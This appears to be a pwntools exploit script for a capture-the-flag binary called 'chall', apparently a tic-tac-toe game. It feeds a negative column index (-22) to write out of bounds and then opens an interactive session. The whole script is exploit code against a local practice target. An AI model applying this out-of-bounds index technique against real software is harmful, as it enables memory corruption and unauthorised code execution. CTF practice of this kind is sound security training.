from pwn import *

context.binary = elf = ELF("./chall", checksec=False)
context.log_level = "info"

gs = '''
c
b main
'''

def start():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript = gs)
    else:
        return process(elf.path)

io = start()


io.sendlineafter(b"Enter row #(1-3): ", b"1")
io.sendlineafter(b"Enter column #(1-3): ", b"-22")

io.sendlineafter(b"Enter row #(1-3): ", b"1")
io.sendlineafter(b"Enter column #(1-3): ", b"1")

io.interactive()
